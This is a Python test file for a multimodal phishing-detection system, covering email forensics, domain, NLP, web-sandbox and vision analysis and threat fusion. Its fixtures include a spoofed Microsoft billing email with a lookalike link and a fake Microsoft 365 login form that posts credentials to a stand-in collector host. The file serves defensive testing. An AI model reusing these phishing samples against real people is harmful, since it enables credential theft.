from __future__ import annotations

import asyncio

from app.schemas.common import AuthStatus, SeverityLevel
from app.schemas.domain import DomainAnalysisResult
from app.schemas.email import AuthEvaluation, EmailForensicsResult
from app.schemas.nlp import NLPIntentResult
from app.schemas.vision import VisionAnalysisResult
from app.schemas.web import WebSandboxResult
from app.services.domain_analyzer import analyze_domains_and_consistency
from app.services.email_forensics import parse_eml_bytes
from app.services.nlp_engine import get_nlp_engine
from app.services.slm_story import generate_attack_story
from app.services.threat_fusion import fuse_multimodal_evidence
from app.services.vision_engine import get_vision_engine
from app.services.web_sandbox import run_web_sandbox
from tests.test_web_and_vision import _make_synthetic_login_png


def test_corroborated_multimodal_phishing_scores_critical_and_builds_story(test_env):
    raw_eml = (
        b'From: "Microsoft Billing" <billing@secure-update365.net>\r\n'
        b"Reply-To: actor@collector-node.ru\r\n"
        b"Authentication-Results: mx.corp.local; spf=fail; dkim=fail; dmarc=fail\r\n"
        b"Subject: Immediate account suspension within 24h\r\n"
        b"Content-Type: text/html\r\n\r\n"
        b"<p>Immediate account suspension within 24 hours. Verify your password immediately.</p>"
        b'<a href="http://login-microsoft-portal.xyz/auth.php">https://office.com/login</a>'
    )
    email_res = asyncio.run(parse_eml_bytes(raw_eml, enable_live_dns=False))
    nlp_res = get_nlp_engine().analyze(email_res.subject, email_res.text_body)
    html = (
        "<html><head><title>Microsoft 365 Sign in</title></head><body>"
        '<form action="http://collector-node.ru/steal.php" method="POST">'
        '<input type="email" name="email"/><input type="password" name="password"/>'
        "<button>Sign in</button></form></body></html>"
    )
    web_res, _ = asyncio.run(
        run_web_sandbox(
            target_url="http://login-microsoft-portal.xyz/auth.php",
            html_content=html,
            claimed_brand="Microsoft",
            enable_live_capture=False,
        )
    )
    domain_res = analyze_domains_and_consistency(email_res, "http://login-microsoft-portal.xyz/auth.php", web_res.final_url)
    vision_res = get_vision_engine().analyze(
        image_bytes=_make_synthetic_login_png(),
        landing_url=web_res.final_url,
        page_title=web_res.page_title,
        dom_has_crp=web_res.is_credential_requiring_page,
    )

    fusion = fuse_multimodal_evidence(email_res, domain_res, nlp_res, web_res, vision_res)
    assert fusion.severity == SeverityLevel.CRITICAL
    assert fusion.threat_score >= 90
    assert len(fusion.corroborated_factors) == 4

    story = asyncio.run(
        generate_attack_story(email_res, domain_res, nlp_res, web_res, vision_res, fusion, enable_slm=False)
    )
    assert len(story.stages) == 7
    assert story.privacy_guaranteed_local is True
    assert len(story.evidence_graph.nodes) >= 5
    assert len(story.evidence_graph.edges) >= 4


def test_missing_undefined_evidence_never_treated_as_proof_of_legitimacy(test_env):
    email_res = EmailForensicsResult(
        present=True,
        auth=AuthEvaluation(spf=AuthStatus.UNDEFINED, dkim=AuthStatus.UNDEFINED, dmarc=AuthStatus.UNDEFINED),
    )
    fusion = fuse_multimodal_evidence(
        email_res=email_res,
        domain_res=DomainAnalysisResult(present=False),
        nlp_res=NLPIntentResult(present=False),
        web_res=WebSandboxResult(present=True, capture_status="OFFLINE_SKIPPED"),
        vision_res=VisionAnalysisResult(present=False, vision_backend="skipped"),
    )
    assert fusion.confidence_boundary.missing_or_undefined_count >= 2
    assert fusion.confidence_boundary.evidence_completeness < 0.5
    assert "never treated as affirmative proof of legitimacy" in fusion.confidence_boundary.boundary_note
